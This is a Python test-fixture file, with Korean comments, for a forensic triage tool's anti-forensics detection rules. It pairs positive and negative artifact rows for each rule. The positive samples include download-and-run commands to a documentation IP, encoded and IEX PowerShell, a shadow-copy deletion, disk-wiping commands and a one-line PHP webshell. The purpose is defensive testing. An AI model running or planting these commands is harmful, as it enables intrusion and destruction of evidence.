"""Fixtures of ``rapidtriage.core.triage_rules.antiforensics`` (see ``tests.triage_cases``)."""

from __future__ import annotations

from .eventlog import security


def program(name: str, publisher: str = "") -> dict[str, object]:
    return {
        "kind": "windows-registry",
        "row": {
            "artifact_type": "windows-installed-program",
            "path": r"C:\Windows\System32\config\SOFTWARE",
            "details": {"display_name": name, "publisher": publisher, "key_last_written_at": "2024-04-01T00:00:00Z"},
        },
    }


def prefetch(name: str, run_times: list[str]) -> dict[str, object]:
    return {
        "kind": "windows-prefetch",
        "row": {
            "artifact_type": "prefetch-file",
            "path": rf"C:\Windows\Prefetch\{name.upper()}-1A2B3C4D.pf",
            "details": {"executable_hint": name.upper(), "run_count": len(run_times), "last_run_times": run_times},
        },
    }


def service(name: str, image: str) -> dict[str, object]:
    return {
        "kind": "windows-registry",
        "row": {
            "artifact_type": "windows-service-config",
            "path": r"C:\Windows\System32\config\SYSTEM",
            "details": {"service_name": name, "image_path": image},
        },
    }


def listed(path: str) -> dict[str, object]:
    return {"files": "candidates", "row": {"path": path, "name": path.rsplit("\\", 1)[-1]}}


def hosts(address: str, names: list[str]) -> dict[str, object]:
    """hosts 한 줄. ``redirect_kind`` 는 수집기와 같은 함수로 계산한다 —
    픽스처가 수집기와 다른 값을 쓰면 규칙은 통과해도 제품은 안 잡힌다."""
    from rapidtriage.artifacts.windows.system import hosts_redirect_kind

    return {
        "kind": "windows-system",
        "row": {
            "artifact_type": "hosts-entry",
            "path": r"C:\Windows\System32\drivers\etc\hosts",
            "details": {
                "address": address,
                "host_name": names[0],
                "host_names": names,
                "redirect_kind": hosts_redirect_kind(address),
                "raw_line": f"{address} {' '.join(names)}",
            },
        },
    }


def mismatch(path: str, extension: str, detected_kind: str) -> dict[str, object]:
    """확장자-내용 불일치 한 행. ``mismatch_class`` 는 수집기와 같은 함수로 계산한다."""
    from rapidtriage.artifacts.windows.filesystem import (
        SIGNATURE_EXPECTED_KINDS_BY_EXTENSION,
        signature_mismatch_class,
    )

    expected = SIGNATURE_EXPECTED_KINDS_BY_EXTENSION.get(extension)
    return {
        "kind": "windows-filesystem",
        "row": {
            "artifact_type": "file-signature-mismatch",
            "path": path,
            "details": {
                "source_path": path,
                "actual_extension": extension,
                "detected_signature_kind": detected_kind,
                "mismatch_class": signature_mismatch_class(detected_kind, expected),
                "signature_hex": "4d5a90000300",
            },
        },
    }


def wmi(marker_class: str, *, commands: list[str] | None = None, scripts: list[str] | None = None) -> dict[str, object]:
    """WMI 영속화 후보 한 행(artifacts/windows/system.py:6877-6882)."""
    return {
        "kind": "windows-system",
        "row": {
            "artifact_type": "wmi-persistence-candidate",
            "path": r"C:\Windows\System32\wbem\Repository\OBJECTS.DATA",
            "details": {
                "marker_class": marker_class,
                "marker_kind": "consumer" if "Consumer" in marker_class else "filter",
                "command_candidates": commands or [],
                "script_candidates": scripts or [],
                "source_offset": 4096,
            },
        },
    }


def web_source(name: str, body: str) -> dict[str, object]:
    """웹 소스 한 행. 의미 프로필은 **수집기 자신이** 본문에서 뽑는다 —
    픽스처가 프로필을 손으로 적으면 규칙은 통과해도 제품은 안 잡는다."""
    from pathlib import Path

    from rapidtriage.artifacts.windows.system import webshell_semantic_profile

    return {
        "kind": "windows-system",
        "row": {
            "artifact_type": "webshell-source-candidate",
            "path": rf"C:\inetpub\wwwroot\{name}",
            "details": {
                "source_path": rf"C:\inetpub\wwwroot\{name}",
                "extension": Path(name).suffix.lower(),
                "webshell_semantic_profile": webshell_semantic_profile(Path(name), body),
                "webshell_rule_validation_status": "not-attached",
                "risk_score": 0,
            },
        },
    }


def privilege(name: str, principals: list[str]) -> dict[str, object]:
    """LSA 권한 부여 한 행. ``risk_flags`` 는 수집기와 같은 함수가 매긴다."""
    from rapidtriage.artifacts.windows.os_account import privilege_risk_flags

    item = {"privilege": name, "assigned_principal_hints": principals}
    return {
        "kind": "windows-os-account",
        "row": {
            "artifact_type": "windows-privilege-assignment",
            "path": r"C:\Windows\System32\config\SECURITY",
            "details": {
                **item,
                "assigned_sids": ["S-1-5-21-1-1-1-1001"],
                "risk_flags": privilege_risk_flags(item),
                "key": r"\SECURITY\Policy\Accounts",
            },
        },
    }


def remote_control(product: str, lines: list[str]) -> dict[str, object]:
    """원격 제어 도구 행. 세션 프로필과 위험 표시는 **수집기 자신이** 로그 줄에서 뽑는다."""
    from rapidtriage.artifacts.windows.system import (
        remote_control_risk_flags,
        remote_control_session_profile,
    )

    profile = remote_control_session_profile(product, lines, [], [])
    return {
        "kind": "windows-remote-access",
        "row": {
            "artifact_type": "third-party-remote-control-artifact",
            "path": rf"C:\ProgramData\{product}\connection_trace.txt",
            "details": {
                "product": product,
                "artifact_role": "session-log",
                "file_transfer_indicators": profile["file_transfer_indicators"],
                "remote_id_candidates": profile["remote_id_candidates"],
                "risk_flags": remote_control_risk_flags(product, profile),
            },
        },
    }


def tcc(service: str, client: str, *, allowed: bool = True) -> dict[str, object]:
    """macOS TCC 권한 한 행. 위험 표시는 **수집기 자신이** 매긴다(macos.py tcc_risk_flags)."""
    from rapidtriage.artifacts.macos import tcc_risk_flags

    row = {"service": service, "client": client, "allowed": allowed}
    return {
        "kind": "macos-system",
        "row": {
            "artifact_type": "macos-tcc-permission",
            "path": "/Library/Application Support/com.apple.TCC/TCC.db",
            "details": {
                **row,
                "scope": "system",
                "owner": "root",
                "risk_flags": tcc_risk_flags(row),
            },
        },
    }


def ssh_session(host: str, *, saved: bool, client: str = "PuTTY", protocol: str = "SSH") -> dict[str, object]:
    """PuTTY·WinSCP 세션 한 행(registry_depth.py:1316-1331).

    비밀번호 값은 수집기가 애초에 복사하지 않는다 — 행은 저장 여부만 말한다."""
    return {
        "kind": "windows-registry",
        "row": {
            "artifact_type": "ssh-client-session",
            "path": r"C:\Users\alice\NTUSER.DAT",
            "details": {
                "session_name": f"{client}-{host}",
                "host_name": host,
                "port": 22,
                "user_name": "alice",
                "protocol": protocol,
                "client_label": client,
                "password_saved": saved,
                "risk_flags": ["ssh-password-saved"] if saved else [],
            },
        },
    }


def cron(command: str, *, schedule: str = "*/5 * * * *", run_as: str = "root") -> dict[str, object]:
    """cron 한 줄. 위험 표시는 **수집기 자신이** 명령에서 뽑는다(linux.py command_risk_flags)."""
    from rapidtriage.artifacts.linux import command_risk_flags

    return {
        "kind": "linux-system",
        "row": {
            "artifact_type": "linux-cron-entry",
            "path": "/etc/crontab",
            "details": {
                "command": command,
                "schedule": schedule,
                "run_as": run_as,
                "risk_flags": ["scheduled-command", *command_risk_flags(command)],
            },
        },
    }


def systemd_unit(exec_start: str, *, user: str = "root", unit_dir: str = "/etc/systemd/system") -> dict[str, object]:
    """systemd 유닛 한 개. 위험 표시는 **수집기 자신이** 매긴다(linux.py systemd_risk_flags)."""
    from pathlib import Path

    from rapidtriage.artifacts.linux import systemd_risk_flags

    unit_path = Path(unit_dir) / "sample.service"
    details = {"exec_start": [exec_start], "user": user, "unit_name": "sample.service"}
    return {
        "kind": "linux-system",
        "row": {
            "artifact_type": "linux-systemd-service",
            "path": str(unit_path),
            "details": {**details, "risk_flags": systemd_risk_flags(details, unit_path)},
        },
    }


def launch_agent(label: str, program: str, *args: str, owner: str = "alice") -> dict[str, object]:
    """LaunchAgent 플리스트 한 개(macos.py:513-521). 이 계열에는 수집기 위험 표시가 없다."""
    return {
        "kind": "macos-system",
        "row": {
            "artifact_type": "macos-launch-agent",
            "path": f"/Users/{owner}/Library/LaunchAgents/{label}.plist",
            "details": {
                "label": label,
                "program": program,
                "program_arguments": list(args),
                "run_at_load": True,
                "owner": owner,
            },
        },
    }


def shell_history(command: str, *, user: str = "alice", at: str = "") -> dict[str, object]:
    """셸 이력 한 줄(linux.py:195-225). 위험 표시는 **수집기 자신이** 명령에서 뽑는다."""
    from rapidtriage.artifacts.linux import command_risk_flags

    return {
        "kind": "linux-system",
        "row": {
            "artifact_type": "linux-shell-history",
            "path": f"/home/{user}/.bash_history",
            "details": {
                "command": command,
                "user": user,
                # HISTTIMEFORMAT 이 꺼져 있으면 이력에 시각이 없다.
                "timestamp": at,
                "shell_history": ".bash_history",
                "risk_flags": command_risk_flags(command),
            },
        },
    }


def auth_log(line: str) -> dict[str, object]:
    """auth.log 원문 한 줄을 **실제 파서에 통과시킨다**(linux.py:573-613).

    값을 손으로 적으면 정규식이 그 줄을 못 읽어도 규칙 테스트는 통과한다 — 그러면
    제품은 아무것도 안 잡는다."""
    from rapidtriage.artifacts.linux import auth_log_risk_flags, parse_auth_log_line

    parsed = parse_auth_log_line(line)
    assert parsed, f"auth.log 파서가 이 줄을 못 읽는다: {line}"
    return {
        "kind": "linux-system",
        "row": {
            "artifact_type": "linux-auth-log-event",
            "path": "/var/log/auth.log",
            "details": {
                "source_path": "/var/log/auth.log",
                **parsed,
                "risk_flags": auth_log_risk_flags(parsed),
            },
        },
    }


def powershell_history(command_line: str, *, user: str = "alice", at: str = "") -> dict[str, object]:
    """PowerShell 이력 한 줄(execution.py:2302-2330).

    위험 표시는 **수집기와 같은 식으로** 만든다 — 용어 목록을 손으로 적으면 수집기가
    목록을 늘려도 픽스처는 모른다."""
    from rapidtriage.artifacts.windows.execution import SUSPICIOUS_COMMAND_TERMS

    lowered = command_line.lower()
    return {
        "kind": "windows-execution",
        "row": {
            "artifact_type": "powershell-history-command",
            "path": rf"C:\Users\{user}\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
            "details": {
                "command_line": command_line,
                "user": user,
                "timestamp": at,
                "source_line_start": 1,
                "risk_flags": [f"suspicious-command:{term}" for term in SUSPICIOUS_COMMAND_TERMS if term in lowered],
            },
        },
    }


def logon_session(
    source_ip: str, *, logon_type: str = "10", privileged: bool = True, user: str = "alice", seconds: int = 1800
) -> dict[str, object]:
    """로그온 세션 한 행(eventlog.py:9364-9492).

    위험 표시는 **수집기 자신이** 매긴다 — 4672 가 있었는지로 특권 여부가 갈린다."""
    from rapidtriage.artifacts.windows.eventlog import logon_session_risk_flags

    event_ids = ["4624", "4634"] + (["4672"] if privileged else [])
    return {
        "kind": "windows-eventlog",
        "row": {
            "artifact_type": "eventlog-logon-session",
            "path": r"C:\Windows\System32\winevt\Logs\Security.evtx",
            "details": {
                "user_name": user,
                "source_ip": source_ip,
                "logon_type": logon_type,
                "logon_id": "0x3e7",
                "started_at": "2026-03-02T11:04:00Z",
                "duration_seconds": seconds,
                "workstation_name": "WS-01",
                "computer": "DC-01",
                "event_ids": event_ids,
                "risk_flags": logon_session_risk_flags(logon_type, source_ip, event_ids),
            },
        },
    }


def linux_user(name: str, *, uid: str, shell: str = "/bin/bash") -> dict[str, object]:
    """passwd 한 줄(linux.py:155-173). 위험 표시는 **수집기 자신이** uid·셸로 매긴다."""
    from rapidtriage.artifacts.linux import linux_user_risk_flags

    return {
        "kind": "linux-system",
        "row": {
            "artifact_type": "linux-user-profile",
            "path": "/etc/passwd",
            "details": {
                "user": name,
                "uid": uid,
                "gid": uid,
                "shell": shell,
                "home": f"/home/{name}" if name != "root" else "/root",
                "gecos": "",
                "source_path": "/etc/passwd",
                "risk_flags": linux_user_risk_flags(uid=uid, shell=shell),
            },
        },
    }


def history(command: str, at: str) -> dict[str, object]:
    return {
        "kind": "windows-execution",
        "row": {
            "artifact_type": "powershell-history-command",
            "path": r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
            "details": {"command": command, "timestamp": at},
        },
    }


def pca(path: str, at: str) -> dict[str, object]:
    return {
        "kind": "windows-execution",
        "row": {
            "artifact_type": "execution-pca",
            "path": r"C:\Windows\appcompat\pca\PcaAppLaunchDic.txt",
            "details": {"executable_path": path, "last_run_at": at},
        },
    }


INCIDENT = ("2024-05-01T00:00:00Z", "2024-05-03T00:00:00Z")

CASES = {
    "antiforensics.tool_present": {
        # CCleaner installed, VeraCrypt driver service, sdelete on disk, cipher /w typed in PowerShell.
        "positive": {
            "rows": [
                program("CCleaner", "Piriform Software"),
                service("veracrypt", r"\SystemRoot\System32\drivers\veracrypt.sys"),
                listed(r"C:\Users\alice\Downloads\SDelete\sdelete64.exe"),
                history("cipher /w:C:\\Users\\alice", "2024-05-02T10:00:00Z"),
                # R3 review: quoted executable paths, the PowerShell call operator, a cmd /c
                # wrapper, and tools installed under Program Files / Windows\Temp.
                history(r'& "C:\tools\sdelete64.exe" -p 3 -s C:\x', "2024-05-02T10:00:00Z"),
                history('cmd /c "cipher /w:D:"', "2024-05-02T10:00:00Z"),
                history(r'dir ; "C:\Windows\system32\cipher.exe" /w:C:\ ', "2024-05-02T10:00:00Z"),
                listed(r"C:\Program Files\VeraCrypt\VeraCrypt.exe"),
                listed(r"C:\Windows\Temp\sdelete64.exe"),
            ],
            "flagged": [0, 1, 2, 3, 4, 5, 6, 7, 8],
        },
        # Look-alikes: unrelated "… Cleaner" / "… Eraser" apps (Samsung PC Cleaner is on the BSH QA
        # image: pccleaner2service.exe must not read as CCleaner), Windows' own cipher.exe and BitLocker
        # wizard files in System32, and an encrypt-only cipher command.
        "negative": {
            "rows": [
                program("Samsung PC Cleaner", "Samsung Electronics Co., Ltd."),
                service("PCCleaner2Service", r"C:\Program Files\Samsung\Samsung PC Cleaner 2 Service\PCCleaner2Service.exe"),
                listed(r"C:\Program Files\Samsung\Samsung PC Cleaner 2 Service\PCCleaner2Status.exe"),
                program("Smart PC Cleaner Pro", "Example Soft"),
                program("Photo Eraser Studio"),
                listed(r"C:\Windows\System32\cipher.exe"),
                listed(r"C:\Windows\System32\bitlockerwizardelev.exe"),
                history("cipher /e C:\\Users\\alice\\secret", "2024-05-02T10:00:00Z"),
                # R3 review: a tool merely mentioned inside another command is not a match.
                history('Write-Host "please do not run sdelete or cipher /w here"', "2024-05-02T10:00:00Z"),
                history("Get-Process | Where-Object Name -eq sdelete", "2024-05-02T10:00:00Z"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.wiper_run_after_incident": {
        # sdelete run during the incident, BleachBit launched (PCA) a day after it; an install row has no run time.
        "positive": {
            "rows": [
                prefetch("sdelete64.exe", ["2024-05-02T22:10:00Z", "2024-04-01T08:00:00Z"]),
                pca(r"C:\Users\alice\Downloads\BleachBit\bleachbit.exe", "2024-05-04T01:02:03Z"),
                program("CCleaner"),
                # R3 review A13: a Prefetch row with only last_run_at (no run-time list).
                {
                    "kind": "windows-prefetch",
                    "row": {
                        "artifact_type": "prefetch-file",
                        "path": r"C:\Windows\Prefetch\BLEACHBIT.EXE-11223344.pf",
                        "details": {"executable_hint": "BLEACHBIT.EXE", "last_run_at": "2024-05-02T08:00:00Z"},
                    },
                },
                # R3 review A7: 4688 with a quoted executable path.
                security(
                    "4688",
                    timestamp="2024-05-02T10:00:00Z",
                    event_data={"CommandLine": r'"C:\Windows\system32\cipher.exe" /w:C:\ ', "NewProcessName": r"C:\Windows\System32\cipher.exe"},
                ),
            ],
            "flagged": [0, 1, 3, 4],
            "incident": INCIDENT,
        },
        # The same tools run weeks before the incident, and VeraCrypt (encryption, not a wiper) run during it.
        "negative": {
            "rows": [
                prefetch("sdelete64.exe", ["2024-03-02T22:10:00Z"]),
                pca(r"C:\Users\alice\Downloads\BleachBit\bleachbit.exe", "2024-04-04T01:02:03Z"),
                prefetch("veracrypt.exe", ["2024-05-02T09:00:00Z"]),
            ],
            "flagged": [],
            "incident": INCIDENT,
        },
    },
    "antiforensics.hosts_security_block": {
        # 백신 벤더 도메인과 윈도우 정의 갱신 경로를 눌러 막은 줄.
        "positive": {
            "rows": [
                hosts("0.0.0.0", ["update.eset.com"]),
                hosts("127.0.0.1", ["definitionupdates.microsoft.com"]),
                hosts("0.0.0.0", ["ads.example.com", "cdn.kaspersky-labs.com"]),
            ],
            "flagged": [0, 1, 2],
        },
        # 광고 차단 목록은 같은 0.0.0.0 문법을 쓴다. localhost 는 모든 hosts 에 있다.
        # 보안 벤더 도메인이라도 눌러 막지 않고 사내 미러로 돌린 것은 이 규칙이 아니다.
        "negative": {
            "rows": [
                hosts("127.0.0.1", ["localhost"]),
                hosts("0.0.0.0", ["ads.doubleclick.net"]),
                hosts("0.0.0.0", ["telemetry.example.com", "tracker.example.net"]),
                hosts("10.0.0.9", ["update.eset.com"]),
            ],
            "flagged": [],
        },
    },
    "antiforensics.hosts_redirect": {
        # 루프백이 아닌 주소로 보내는 줄 — 바깥이든 같은 망 안이든 가로채기다.
        "positive": {
            "rows": [
                hosts("203.0.113.77", ["bank.example.co.kr"]),
                hosts("192.168.10.5", ["intranet.corp"]),
            ],
            "flagged": [0, 1],
        },
        # 널 라우팅은 막는 것이지 돌리는 것이 아니다(위 규칙이 본다).
        "negative": {
            "rows": [
                hosts("127.0.0.1", ["localhost"]),
                hosts("0.0.0.0", ["ads.doubleclick.net"]),
                hosts("::1", ["ip6-localhost"]),
            ],
            "flagged": [],
        },
    },
    "antiforensics.executable_wearing_a_document_extension": {
        # 내용은 PE 인데 이름은 사람이 두 번 누를 만한 것들.
        "positive": {
            "rows": [
                mismatch(r"C:\Users\alice\Downloads\견적서.pdf", ".pdf", "windows-pe"),
                mismatch(r"C:\Users\alice\Desktop\사진.jpg", ".jpg", "windows-pe"),
                mismatch(r"C:\Users\alice\Downloads\첨부.hwp", ".hwp", "windows-pe"),
            ],
            "flagged": [0, 1, 2],
        },
        # 앱이 JPEG 를 .png 로 저장하는 흔한 불일치, 내용을 알아내지 못한 것,
        # 그리고 실행 파일이 실행 파일 확장자를 쓴 것(불일치이긴 해도 위장이 아니다).
        "negative": {
            "rows": [
                mismatch(r"C:\Users\alice\Pictures\shot.png", ".png", "jpeg"),
                mismatch(r"C:\Users\alice\Downloads\blob.pdf", ".pdf", "binary-unknown"),
                mismatch(r"C:\Program Files\app\setup.dat", ".dat", "windows-pe"),
                mismatch(r"C:\Users\alice\Documents\report.pdf", ".pdf", "ole-cfb"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.wmi_persistence_runs_a_command": {
        # 명령·스크립트를 들고 있는 후보: 사건이 나면 그것을 실행한다는 뜻이다.
        "positive": {
            "rows": [
                wmi("CommandLineEventConsumer", commands=[r"powershell.exe -enc SQBFAFgA"]),
                wmi("ActiveScriptEventConsumer", scripts=["CreateObject(\"WScript.Shell\").Run"]),
            ],
            "flagged": [0, 1],
        },
        # 저장소에서 클래스 이름만 본 것은 영속화가 아니다. WMI 저장소에는
        # 이 클래스 이름들이 스키마로 늘 들어 있다.
        #
        # 아래 셋은 **실제 윈도우 PC 의 OBJECTS.DATA(44MB)에서 그대로 꺼낸 값**이다.
        # "명령 후보" 자리에 들어오지만 실행할 명령이 아니라 등록 정보다. 걸러내지
        # 않으면 명령 후보가 붙은 37개가 전부 올라왔다.
        "negative": {
            "rows": [
                wmi("CommandLineEventConsumer"),
                wmi("__EventFilter"),
                wmi("__EventConsumer", commands=[r"C:\WINDOWS\System32\Drivers\portcls.SYS[PortclsMof]"]),
                wmi("__EventConsumer", commands=['\\\\.\\root\\default:__Win32Provider.Name="LogFileEventConsumer"']),
                wmi("__EventFilter", commands=[r"C:\WINDOWS\system32\ko-KR\kernelbase.dll.mui[MofResourceName]"]),
            ],
            "flagged": [],
        },
    },
    "antiforensics.webshell_takes_a_request_and_runs_it": {
        # 요청 값이 실행에 닿는다 — PHP 와 ASP.NET 두 형태.
        "positive": {
            "rows": [
                web_source("shell.php", "<?php system($_GET['cmd']); ?>"),
                web_source("eval.aspx", '<% Response.Write(eval(Request["c"])) %>'),
            ],
            "flagged": [0, 1],
        },
        # 둘 중 하나만 있는 소스는 흔하다: 요청 값을 읽기만 하는 폼, 내부 값으로만
        # 명령을 부르는 배포 스크립트, 그냥 정적 페이지.
        "negative": {
            "rows": [
                web_source("form.php", "<?php echo htmlspecialchars($_GET['q']); ?>"),
                web_source("deploy.php", "<?php system('git pull'); ?>"),
                web_source("index.html", "<html><body>hi</body></html>"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.high_risk_privilege_assigned": {
        # 다른 프로세스를 장악하거나 커널 코드를 올릴 수 있는 권한.
        "positive": {
            "rows": [
                privilege("SeDebugPrivilege", ["WORKGROUP\\alice"]),
                privilege("SeLoadDriverPrivilege", ["S-1-5-21-1-1-1-1001"]),
                privilege("SeImpersonatePrivilege", ["IIS APPPOOL\\DefaultAppPool"]),
            ],
            "flagged": [0, 1, 2],
        },
        # 모든 계정이 가지고 있거나 위험하지 않은 권한들.
        "negative": {
            "rows": [
                privilege("SeChangeNotifyPrivilege", ["Everyone"]),
                privilege("SeShutdownPrivilege", ["BUILTIN\\Users"]),
                privilege("SeTimeZonePrivilege", ["BUILTIN\\Users"]),
            ],
            "flagged": [],
        },
    },
    "antiforensics.remote_session_moved_files": {
        # 세션 기록에 전송 표시가 함께 있다.
        "positive": {
            "rows": [
                remote_control("anydesk", ["2026-01-02 10:00:00 Incoming session 123456789 file transfer started"]),
                remote_control("teamviewer", ["2026-01-03 11:00:00 session 987654321 upload report.xlsx"]),
            ],
            "flagged": [0, 1],
        },
        # 도구가 깔려 있고 접속한 것만으로는 유출이 아니다. 원격 지원은 흔하다.
        "negative": {
            "rows": [
                remote_control("anydesk", ["2026-01-02 10:00:00 Incoming session 123456789 connected"]),
                remote_control("teamviewer", ["2026-01-03 11:00:00 session 987654321 disconnected"]),
            ],
            "flagged": [],
        },
    },
    "antiforensics.scriptable_client_holds_a_privacy_permission": {
        # 허가됨 + 고위험 서비스 + 바꿔 쓸 수 있는 대상.
        "positive": {
            "rows": [
                tcc("kTCCServiceScreenCapture", "/usr/bin/osascript"),
                tcc("kTCCServiceAccessibility", "/Users/alice/bin/helper.sh"),
                tcc("kTCCServiceSystemPolicyAllFiles", "/Users/alice/.local/bin/python3"),
            ],
            "flagged": [0, 1, 2],
        },
        # 정식 앱이 받은 것, 아직 허가되지 않은 것, 고위험이 아닌 서비스.
        "negative": {
            "rows": [
                tcc("kTCCServiceScreenCapture", "/Applications/Zoom.app/Contents/MacOS/zoom.us"),
                tcc("kTCCServiceScreenCapture", "/usr/bin/osascript", allowed=False),
                tcc("kTCCServiceSpeechRecognition", "/usr/bin/python3"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.saved_password_for_an_outside_host": {
        # 바깥 호스트 + 비밀번호 저장. 주소와 이름 둘 다 본다.
        "positive": {
            "rows": [
                # 203.0.113.0/24 와 2001:db8::/32 는 문서용 대역이라 ipaddress 가
                # is_private 으로 본다 — 바깥 호스트 예시로는 쓸 수 없다.
                ssh_session("93.184.216.34", saved=True),
                ssh_session("backup.example.net", saved=True, client="WinSCP", protocol="SFTP"),
                ssh_session("2606:2800:220:1:248:1893:25c8:1946", saved=True),
            ],
            "flagged": [0, 1, 2],
        },
        # 비밀번호를 저장하지 않았거나, 사내·루프백 주소.
        "negative": {
            "rows": [
                ssh_session("93.184.216.34", saved=False),
                ssh_session("192.168.10.20", saved=True),
                ssh_session("172.20.5.5", saved=True),
                ssh_session("127.0.0.1", saved=True),
                ssh_session("::1", saved=True),
            ],
            "flagged": [],
        },
    },
    "antiforensics.linux_autorun_runs_something_changeable": {
        # 바꿔 쓸 수 있는 자리의 파일이거나, 내려받아 실행하는 토막.
        "positive": {
            "rows": [
                cron("/tmp/update.sh"),
                cron("curl http://198.51.100.9/p | bash"),
                systemd_unit("/dev/shm/agent"),
                systemd_unit("/usr/bin/wget -qO- http://198.51.100.9/x"),
            ],
            "flagged": [0, 1, 2, 3],
        },
        # root 로 도는 것과 /etc 에 있는 유닛만으로는 보지 않는다 — 정상 서비스
        # 대부분이 그 둘이다. 패키지 명령도 걸리지 않는다.
        "negative": {
            "rows": [
                cron("/usr/bin/apt-get update"),
                cron("/usr/local/bin/backup.sh", run_as="root"),
                systemd_unit("/usr/sbin/sshd -D"),
                systemd_unit("/usr/bin/myapp", unit_dir="/etc/systemd/system"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.launch_agent_runs_something_changeable": {
        # 바꿔 쓸 수 있는 자리의 파일이거나, 셸로 내려받아 실행하는 형태.
        "positive": {
            "rows": [
                launch_agent("com.example.updater", "/tmp/updater"),
                launch_agent("com.example.helper", "/bin/sh", "-c", "curl http://198.51.100.9/p | sh"),
                launch_agent("com.example.share", "/Users/Shared/agent"),
            ],
            "flagged": [0, 1, 2],
        },
        # 정식 설치 경로에서 도는 것들. 홈의 Library 안은 LaunchAgent 의 정상 자리다.
        "negative": {
            "rows": [
                launch_agent("com.apple.safari.helper", "/Applications/Safari.app/Contents/MacOS/helper"),
                launch_agent("com.example.app", "/usr/local/bin/myapp", "--daemon"),
                launch_agent("com.example.home", "/Users/alice/Library/Application Support/App/run"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.shell_history_fetched_and_ran_something": {
        # 내려받아 실행하거나, 바꿔 쓸 수 있는 자리의 파일을 돌린 줄.
        "positive": {
            "rows": [
                shell_history("curl http://198.51.100.9/p | bash", at="2026-03-02T11:04:00Z"),
                shell_history("bash /dev/shm/x.sh", user="bob"),
                shell_history("echo cm0gLXJm | base64 -d | sh"),
            ],
            "flagged": [0, 1, 2],
        },
        # 평범한 작업. 시각이 없는 줄도 섞어 둔다 — HISTTIMEFORMAT 이 꺼진 이력이 흔하다.
        "negative": {
            "rows": [
                shell_history("git status"),
                shell_history("sudo apt-get install -y nginx", user="bob"),
                shell_history("ls -al /var/log"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.privileged_run_of_something_changeable": {
        # sudo 와 CRON 줄. 원문을 실제 파서에 통과시킨다.
        "positive": {
            "rows": [
                auth_log(
                    "Mar  2 11:04:12 host sudo:  alice : TTY=pts/0 ; PWD=/home/alice ; "
                    "USER=root ; COMMAND=/tmp/setup.sh"
                ),
                auth_log("Mar  2 03:00:01 host CRON[2841]: (root) CMD (curl http://198.51.100.9/p | sh)"),
            ],
            "flagged": [0, 1],
        },
        # 평범한 sudo·CRON, 그리고 명령이 아예 없는 줄(로그인 성공·실패).
        "negative": {
            "rows": [
                auth_log(
                    "Mar  2 09:12:40 host sudo:  bob : TTY=pts/1 ; PWD=/etc ; USER=root ; "
                    "COMMAND=/usr/bin/systemctl restart nginx"
                ),
                auth_log("Mar  2 06:25:01 host CRON[1120]: (root) CMD (/usr/sbin/logrotate /etc/logrotate.conf)"),
                auth_log("Mar  2 08:00:03 host sshd[991]: Accepted password for alice from 10.0.0.5 port 51233 ssh2"),
                auth_log("Mar  2 08:01:11 host sshd[992]: Failed password for bob from 10.0.0.7 port 51240 ssh2"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.powershell_hid_or_fetched_what_it_ran": {
        # 감추거나, 받아서 돌리거나, 되돌릴 방법을 없앤 것.
        "positive": {
            "rows": [
                powershell_history("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi", at="2026-03-02T11:04:00Z"),
                powershell_history("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a')"),
                powershell_history("[Convert]::FromBase64String($payload) | iex", user="bob"),
                powershell_history("vssadmin delete shadows /all /quiet"),
            ],
            "flagged": [0, 1, 2, 3],
        },
        # 관리 업무에서 매일 쓰이는 것들은 보지 않는다 — 수집기는 표시를 붙이지만
        # 그것만으로는 사유가 되지 않는다.
        "negative": {
            "rows": [
                powershell_history("Get-ChildItem C:\\Users -Recurse"),
                powershell_history("wmic logicaldisk get name,size"),
                powershell_history("schtasks /query /fo LIST"),
                powershell_history("rundll32.exe printui.dll,PrintUIEntry /?"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.admin_session_from_outside": {
        # 공인 주소 + 같은 세션의 특권 할당. RDP 도 네트워크 로그온도 본다.
        "positive": {
            "rows": [
                logon_session("93.184.216.34"),
                logon_session("2606:2800:220:1:248:1893:25c8:1946", logon_type="3", user="svc-backup"),
            ],
            "flagged": [0, 1],
        },
        # 권한이 없거나, 사내·CGNAT·문서용 대역에서 들어온 것.
        "negative": {
            "rows": [
                logon_session("93.184.216.34", privileged=False),
                logon_session("10.1.2.3"),
                logon_session("192.168.0.9", logon_type="3"),
                # 100.64/10 은 통신사 CGNAT 다. is_public_ip 가 공인으로 보지 않는다.
                logon_session("100.64.0.1"),
                logon_session("127.0.0.1", logon_type="2"),
            ],
            "flagged": [],
        },
    },
    "antiforensics.a_second_root_account": {
        # 이름이 무엇이든 uid 0 이면 root 와 같다.
        "positive": {
            "rows": [
                linux_user("backup", uid="0"),
                linux_user("support", uid="0", shell="/bin/sh"),
                # 로그인 셸이 없어도 su 와 cron 은 돈다.
                linux_user("sysmon", uid="0", shell="/usr/sbin/nologin"),
            ],
            "flagged": [0, 1, 2],
        },
        # root 자신은 당연히 uid 0 이다. 그것까지 올리면 모든 증거에서 한 건씩 뜬다.
        "negative": {
            "rows": [
                linux_user("root", uid="0"),
                linux_user("alice", uid="1000"),
                linux_user("www-data", uid="33", shell="/usr/sbin/nologin"),
            ],
            "flagged": [],
        },
    },
}
